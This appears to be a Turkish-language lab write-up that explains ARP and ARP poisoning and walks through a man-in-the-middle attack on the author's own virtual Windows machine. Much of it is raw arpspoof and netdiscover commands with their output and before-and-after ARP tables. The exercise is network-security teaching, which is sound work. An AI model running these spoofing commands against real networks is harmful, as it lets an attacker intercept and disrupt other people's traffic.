C:\Users\melih>arp -a

Interface: 192.168.1.12 --- 0x4
  Internet Address      Physical Address      Type
  192.168.1.1           30-cc-21-39-0d-ec     dynamic
  192.168.1.2           ec-be-5f-fe-2e-9b     dynamic
  192.168.1.5           14-85-7f-74-7f-39     dynamic
  192.168.1.51          2e-55-ac-57-79-65     dynamic
  192.168.1.67          2e-55-ac-57-79-65     dynamic
  192.168.1.255         ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static
  239.255.255.250       01-00-5e-7f-ff-fa     static
  255.255.255.255       ff-ff-ff-ff-ff-ff     static

1.cihaz için:
1. cihaz:

┌──(root㉿Maxwell)-[/home/maxwell]
└─# arpspoof -i eth0 -t 192.168.1.12 192.168.1.1
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
^C2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
^CCleaning up and re-arping targets...
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
                                                                             
┌──(root㉿Maxwell)-[/home/maxwell]
└─# 

2.cihaz:

┌──(root㉿Maxwell)-[/home/maxwell]
└─# arpspoof -i eth0 -t 192.168.1.1 192.168.1.12
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
^CCleaning up and re-arping targets...
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
                                                                     1. cihaz:

┌──(root㉿Maxwell)-[/home/maxwell]
└─# arpspoof -i eth0 -t 192.168.1.12 192.168.1.1
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
^C2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
^CCleaning up and re-arping targets...
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
                                                                             
┌──(root㉿Maxwell)-[/home/maxwell]
└─# 

2.cihaz:

┌──(root㉿Maxwell)-[/home/maxwell]
└─# arpspoof -i eth0 -t 192.168.1.1 192.168.1.12
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
^CCleaning up and re-arping targets...
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
      

Saldırı anında 2e-55-ac-57-79-65

C:\Users\melih>arp -a

Interface: 192.168.1.12 --- 0x4
  Internet Address      Physical Address      Type
  192.168.1.1           2e-55-ac-57-79-65     dynamic
  192.168.1.2           ec-be-5f-fe-2e-9b     dynamic
  192.168.1.5           14-85-7f-74-7f-39     dynamic
  192.168.1.14          2e-55-ac-57-79-65     dynamic
  192.168.1.51          2e-55-ac-57-79-65     dynamic
  192.168.1.67          2e-55-ac-57-79-65     dynamic
  192.168.1.255         ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static
  239.255.255.250       01-00-5e-7f-ff-fa     static
  255.255.255.255       ff-ff-ff-ff-ff-ff     static


Saldırı sonlandığında 


C:\Users\melih>arp -a

Interface: 192.168.1.12 --- 0x4
  Internet Address      Physical Address      Type
  192.168.1.1           30-cc-21-39-0d-ec     dynamic
  192.168.1.2           ec-be-5f-fe-2e-9b     dynamic
  192.168.1.5           14-85-7f-74-7f-39     dynamic
  192.168.1.14          2e-55-ac-57-79-65     dynamic
  192.168.1.51          2e-55-ac-57-79-65     dynamic
  192.168.1.67          2e-55-ac-57-79-65     dynamic
  192.168.1.255         ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static
  239.255.255.250       01-00-5e-7f-ff-fa     static
  255.255.255.255       ff-ff-ff-ff-ff-ff     static

ARP(Address Resolution Protocol) : Adres Çözümleme Protokolü demektir. Yerel ağda IP adresini bildiği cihazın MAC adresini bulmak için kullanılır. Ağda olan bilgisayarlar birbirleri ile MAC adresleri üzerinden iletişim kurarlar. IP’sini bildiği bir bilgisayara bir paket göndereceği zaman, kaynak(Source) cihaz ARP tablosuna bakar ve hedef(Destination) cihazın MAC adresinin ARP tablosunda olup olmadığını kontrol eder. Eğer ARP tablosunda, hedef cihazın MAC adresi bulunmuyorsa, ARP protokolü çalışır ve IP’sini bildiği cihazın MAC adresini öğrenmek için bulunduğu ağa bir ARP Request(İstek) paketi gönderir. ARP Request paketinin içinde, MAC adresini öğrenmek istediği cihazın IP adresi bulunur. ARP Request’i ağdaki tüm cihazlar alır, IP’nin kendisine ait olmadığını anlayan cihazlar ARP Request paketlerini siler. IP adresinin kendisine ait olduğunu anlayan cihaz, Request paketini alır açar ve MAC Adresi bilgisini, ARP Reply(Cevap) paketi ile kaynak cihaza gönderir.

![image](https://user-images.githubusercontent.com/47897362/197408422-71a583a7-9a82-419f-9073-49a1745a9f1f.png)
ARP Poisoning : Saldırgan, sahte ARP Reply paketlerini, broadcast olarak yerel ağa sürekli gönderir. Hedefine gitmek isteyen cihaz ARP Request talebinde bulunduğu anda, cevap olarak saldırgandan gelen ARP Reply paketini alır. Saldırgan kendini Gateway gibi gösterir ve internete çıkacak kurbanlar, saldırganın cihazı üzerinden internete çıkar. Bu sayede kurbanın tüm trafiğini izleyebilme, verilere erişebilme şansına sahip olur. Bu nedenle ARP Spoofing, MITM(Man in the Middle/Aradaki Adam) saldırıları arasında yer alır.

![image](https://user-images.githubusercontent.com/47897362/197408446-4380b4bc-e32f-4c4d-8b8f-33271c627238.png)
Şimdi şu zafiyeti bir de biz sömürelim!

Sanal makine olarak kurduğum Windows makineye Kali-Linux ile saldırıyı gerçekleştireceğim. Adım adım anlatacağım ve ekran görüntülerini sizlerle paylaşacağım;

Step 1 : Öncelikle Gateway’ımızı öğrenelim.
![image](https://user-images.githubusercontent.com/47897362/197408475-242cbcf4-a83f-49d0-bfd5-2bb16e80c935.png)

Step 2 : ” netdiscover -r 192.198.1.0/24 ” komutu ile kurban cihazımızın IP adresini bulalım.

netdiscover -r 192.168.1.0/24

![image](https://user-images.githubusercontent.com/47897362/197408515-585f0fa4-442e-427c-b588-22b13d947d69.png)

Step 3 : Kurban cihazda ARP tablomuzu görüntüleyelim ve gateway’in MAC adresine bakalım.

![image](https://user-images.githubusercontent.com/47897362/197408549-3bd448b5-dbcd-4faa-9d25-a0a6239ff793.png)

Step 4 : Bir de saldırgan cihazımızın MAC adresini öğrenelim.

![image](https://user-images.githubusercontent.com/47897362/197408591-ccc4f55a-4031-4e19-92e4-b3cd0cb414c4.png)

Step 5 : Kurban cihazda örnek bir ping atalım. Pingimizin sıkıntısız olarak google.com’a ulaşabildiğini görüyoruz.

![image](https://user-images.githubusercontent.com/47897362/197408615-24560c83-67ae-4be9-9350-e88e6f39a7fe.png)

Step 6 : “Arpspoof” yazılımını kullanarak saldırıyı gerçekleştirelim. -i parametresi ile interface’i, -t parametresi ile hedef cihazın IP adresini, -r parametresi ile gateway’in IP adresini belirtiyoruz.

python arpspoof.py -i eth0 -t 192.168.1.12 -r 192.168.1.1

![image](https://user-images.githubusercontent.com/47897362/197408640-a1a7596d-412a-4255-8047-d64a16a06063.png)

Step 7 : Saldırı başladıktan sonra kurban cihazda tekrar arp tablomuzu görüntüleyelim. Gateway’in MAC adresinin, saldırgan cihazın MAC adresi ile değiştiğini göreceğiz.

![image](https://user-images.githubusercontent.com/47897362/197408694-d7d41a2e-f8e2-4e34-bf5e-0dbae8f46e0f.png)

Step 8 : Saldırı başladıktan sonra, kurban cihazda tekrar ping atmayı deneyelim. İnternet bağlantısında problemler olduğunu göreceğiz.

![image](https://user-images.githubusercontent.com/47897362/197408754-fb8896b4-5b34-45ed-87c4-1ba0c8863676.png)


](https://www.includekarabuk.com/kategoriler/cesitliSizmaTeknikleri/Arp-Spoofing-Saldirisi-Nedir-ve-Nasil-Yapilir.php)